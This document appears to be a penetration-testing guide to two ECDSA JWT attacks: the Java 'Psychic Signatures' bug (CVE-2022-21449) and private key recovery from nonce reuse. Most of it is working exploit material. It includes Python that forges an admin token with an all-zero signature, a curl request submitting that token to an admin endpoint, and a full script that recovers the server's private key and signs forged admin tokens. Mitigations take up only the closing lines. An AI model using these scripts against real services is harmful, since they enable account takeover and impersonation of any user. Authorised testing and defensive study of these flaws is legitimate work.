# ECDSA JWT Signature Attacks

## Overview

ECDSA-signed JWTs (using algorithms `ES256`, `ES384`, or `ES512`) are vulnerable to two distinct classes of attack that are unrelated to brute-forcing secrets. First is Java platform bug (CVE-2022-21449) that caused all-zero ECDSA signatures to pass verification on Java 15–18, allowing full token forgery without any key material. Second is implementation flaw where random nonce `k` used during signing is reused across multiple signatures — mathematically allowing complete private key recovery from two JWTs.

Both attacks target ECDSA-specific properties than HMAC or RSA, and both allow attacker to forge JWTs for arbitrary identities.

## Indicators of Vulnerability

- JWT header contains `"alg": "ES256"`, `"ES384"`, or `"ES512"` (ECDSA algorithms)
- Target application runs on Java 15.x, 16.x, 17.0–17.0.2, or 18.0.0 (for CVE-2022-21449)
- Two or more JWTs from different sessions have identical `r` values (first 32 bytes of base64url-decoded signature for ES256) — indicates nonce reuse
- application uses custom or non-standard ECDSA signing implementation than well-tested library (e.g., OpenSSL, Bouncy Castle)
- `java -version` output shows vulnerable version range

## Variant 1: Blank/Null ECDSA Signature (Java 15-18 CVE-2022-21449)

### Exploitation Methodology

Java's ECDSA verification in `sun.security.ec.ECDSAOperations` class failed to check that `r` and `s` components of signature were non-zero before performing modular arithmetic. For ECDSA on curve secp256r1, signature of `(r=0, s=0)` causes division by zero in verification equation, which trivially passes check. This means any JWT with all-zero signature is accepted as valid on affected Java versions, regardless of signing key.

Called "Psychic Signatures" — analogous to blank piece of paper that passes any identity check. CVSS 7.5 per Oracle's rating; independently rated 10.0 by others. Fixed in April 2022 Critical Patch Update (Java 17.0.3+, 18.0.1+, 19+; Java 15 and 16 were unsupported and received no patch).

Steps:
1. Confirm target server runs on vulnerable Java version.
2. Construct JWT with desired claims (e.g., `"sub": "admin"`, `"role": "admin"`).
3. Replace signature segment with base64url encoding of 64 zero bytes (for ES256 / P-256).
4. Submit forged JWT — it will pass ECDSA verification on affected Java versions.

Bouncy Castle's independent ECDSA implementation is NOT affected — it has zero-check in place.

### Example Requests and Responses

**Verify Java version on target (if accessible):**

```bash
# Vulnerable version ranges:
# Java 15.x (all builds)
# Java 16.x (all builds)
# Java 17.0 – 17.0.2
# Java 18.0 – 18.0.0
# Fixed: 17.0.3+, 18.0.1+, 19+
java -version
```

**Proof of concept — blank signature verification (JShell):**

```java
// Demonstrates the vulnerability: blank signature verifies as true on affected Java
import java.security.*
var keys = KeyPairGenerator.getInstance("EC").generateKeyPair()
var blankSignature = new byte[64]  // all zeros — (r=0, s=0)
var sig = Signature.getInstance("SHA256WithECDSAInP1363Format")
sig.initVerify(keys.getPublic())
sig.update("any message".getBytes())
sig.verify(blankSignature)  // returns true on vulnerable Java 15–18!
```

**Forge JWT with blank signature in Python:**

```python
import base64, json

# Step 1: Construct header — keep "alg": "ES256" (do not change to none)
header = base64.urlsafe_b64encode(
    json.dumps({"alg": "ES256", "typ": "JWT"}).encode()
).rstrip(b'=')

# Step 2: Construct payload with desired claims
payload = base64.urlsafe_b64encode(
    json.dumps({"sub": "admin", "role": "admin"}).encode()
).rstrip(b'=')

# Step 3: All-zero 64-byte signature — valid for P-256 / ES256
# For ES384 (P-384) use 96 bytes; for ES512 (P-521) use 132 bytes
signature = base64.urlsafe_b64encode(b'\x00' * 64).rstrip(b'=')

# Step 4: Assemble the JWT
jwt = f"{header.decode()}.{payload.decode()}.{signature.decode()}"
print(jwt)
# This JWT will pass ECDSA verification on vulnerable Java 15–18
```

**Alternatively — lowest-level blank signature:**

```python
blank_signature = bytes(64)  # b'\x00' * 64 — simplest form
```

**Submit forged JWT:**

```bash
# Test against an admin endpoint — expect 200 on vulnerable Java, 401 on patched
curl -H "Authorization: Bearer <forged_jwt>" https://target.example.com/api/admin
```

## Variant 2: ECDSA Nonce Reuse — Private Key Recovery

### Exploitation Methodology

ECDSA signing requires unique random nonce `k` for every signature. Each signature produces two values `(r, s)`, where `r` is function of `k` — meaning two signatures produced with same `k` will have identical `r` values. Given two such signatures `(r, s1)` and `(r, s2)` over different messages (JWT header+payload strings), private key can be algebraically recovered.

This is not flaw in ECDSA itself — it is flawed implementation that fails to generate fresh cryptographically random nonce per signature. Well-tested libraries (OpenSSL, Bouncy Castle) use proper random nonces. Custom implementations or systems that share state across processes may reuse nonces.

Steps:
1. Collect two or more JWTs from application (e.g., from separate sessions or sequential logins).
2. Base64url-decode each JWT's signature (third segment) and compare first 32 bytes (`r` value for ES256). Identical `r` values confirm nonce reuse.
3. Use `ecdsa-key-recovery` library to recover public key, then private key.
4. Sign forged JWT with recovered private key to impersonate any user.

Dependencies: `pip install ecdsa ecdsa-key-recovery pycryptodome`

### Example Requests and Responses

**Detection — check for nonce reuse by comparing `r` values:**

```bash
# Identify JWT algorithm
echo "JWT_HEADER_BASE64" | base64 -d
# Look for: "alg": "ES256" (ECDSA with NIST P-256 and SHA-256)

# Collect multiple JWTs from the application (different sessions)
# Base64-decode each signature segment and compare the first 32 bytes
# Matching first 32 bytes = identical r value = nonce reuse confirmed
```

Visual confirmation of nonce reuse:

```
JWT 1 sig: RGt0uId-XGgJxQz6jWkHj4m79HaRY2vz62DktiaOViug|ICZDZBW...
JWT 2 sig: RGt0uId-XGgJxQz6jWkHj4m79HaRY2vz62DktiaOViug|tCKcpoy...
           ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
           Identical r values (first half) = nonce reuse confirmed
```

**Full private key recovery exploit script:**

```python
import base64
from hashlib import sha256
from Crypto.Util.number import bytes_to_long
from ecdsa.ecdsa import Signature, generator_256
from ecdsa_key_recovery import EcDsaSignature
import ecdsa

# Step 1: Provide two JWTs that share the same r value (nonce reuse)
jwt1 = "eyJhbGciOiJFUzI1NiJ9.eyJ1c2VybmFtZSI6Im1heGltIn0.SIG1"
jwt2 = "eyJhbGciOiJFUzI1NiJ9.eyJ1c2VybmFtZSI6InJhbmRvbSJ9.SIG2"

def get_parts(jwt):
    """Parse a JWT and return (message hash, r, s) for ECDSA recovery."""
    parts = jwt.split('.')
    header_payload = f"{parts[0]}.{parts[1]}"  # the signed message
    # Pad base64url to a multiple of 4 before decoding
    sig = base64.urlsafe_b64decode(parts[2] + '==')
    msghash = bytes_to_long(sha256(header_payload.encode()).digest())
    r = bytes_to_long(sig[:32])   # first 32 bytes = r component (ES256)
    s = bytes_to_long(sig[32:])   # last 32 bytes  = s component (ES256)
    return msghash, r, s

msghash1, r1, s1 = get_parts(jwt1)
msghash2, r2, s2 = get_parts(jwt2)

# Step 2: Verify nonce reuse — r values must be identical
assert r1 == r2, "r values don't match — no nonce reuse detected"

# Step 3: Recover all possible public keys from the first signature
sig1 = Signature(r1, s1)
keys = sig1.recover_public_keys(msghash1, generator_256)

# Step 4: Find the correct public key by verifying both signatures
sig2 = Signature(r2, s2)
pubkey = None
for key in keys:
    if key.verifies(msghash1, sig1) and key.verifies(msghash2, sig2):
        pubkey = key
        break

# Step 5: Recover the private key using nonce reuse math
sample1 = EcDsaSignature((r1, s1), msghash1, pubkey, ecdsa.NIST256p)
sample2 = EcDsaSignature((r2, s2), msghash2, pubkey, ecdsa.NIST256p)
recovered = sample1.recover_nonce_reuse(sample2)  # returns object with .privkey

# recovered.privkey can now sign arbitrary messages as the server
```

**Forge admin JWT using recovered private key:**

```python
import json, base64

# Build forged JWT header and payload
header = base64.urlsafe_b64encode(
    json.dumps({"alg": "ES256"}).encode()
).rstrip(b'=')
payload = base64.urlsafe_b64encode(
    json.dumps({"username": "admin", "email": "admin@target.example.com"}).encode()
).rstrip(b'=')

msg = f"{header.decode()}.{payload.decode()}"
msghash = bytes_to_long(sha256(msg.encode()).digest())

# Sign with the recovered private key using any nonce k
# (in practice use a secure random k; the point is the key is now known)
k = 12345  # any valid nonce value
sig = recovered.privkey.sign(msghash, k)
# Encode sig.r and sig.s as 32-byte big-endian, then base64url the concatenation
```

**Reconnaissance commands:**

```bash
# Step 1: Confirm JWT uses ECDSA
echo "JWT_HEADER" | base64 -d
# Expected: {"alg":"ES256"} or ES384 / ES512

# Step 2: Collect multiple JWTs (login repeatedly, use different sessions)

# Step 3: Quick r-value comparison — base64-decode two signatures and compare first 32 bytes
python3 -c "
import base64, sys
sig1 = base64.urlsafe_b64decode('SIG_PART_OF_JWT1' + '==')
sig2 = base64.urlsafe_b64decode('SIG_PART_OF_JWT2' + '==')
print('r1:', sig1[:32].hex())
print('r2:', sig2[:32].hex())
print('NONCE REUSE:', sig1[:32] == sig2[:32])
"
```

## Validation and Impact Demonstration

- For CVE-2022-21449: confirm forged token with all-zero signature returns `200 OK` from protected endpoint; confirm same token returns `401` after server is patched to Java 17.0.3+ or 18.0.1+.
- For nonce reuse: confirm recovered private key produces valid signatures by signing known JWT and verifying it against server's public key (if obtainable from JWKS endpoint).
- Demonstrate account takeover by forging JWT for specific user identity (e.g., `"sub": "admin"`) and accessing privileged resources.
- Confirm impact scope: ECDSA nonce reuse breaks confidentiality of signing key permanently — even after discovery, all previously issued tokens must be considered compromised.

## Key Takeaways

- CVE-2022-21449 affected Java 15–18 (fixed April 2022): all-zero ECDSA signature bypassed verification due to missing non-zero check in `sun.security.ec.ECDSAOperations`. Bouncy Castle was not affected.
- ECDSA nonce reuse is classical cryptographic attack — only two signatures with same `r` value are needed to recover private key using `ecdsa-key-recovery` library.
- `r` value is first 32 bytes of base64url-decoded signature segment for ES256 (P-256 curve).
- ES256 = ECDSA with NIST P-256 curve and SHA-256; ES384 = P-384; ES512 = P-521. Nonce reuse attack applies to all ECDSA variants.
- Nonce reuse is NOT flaw in ECDSA algorithm — it is always implementation bug. OpenSSL and other well-tested libraries generate proper random nonces.
- Mitigations: upgrade Java past affected range; use well-tested JWT library than custom ECDSA implementations; prefer algorithms with deterministic nonce generation (RFC 6979) where available.
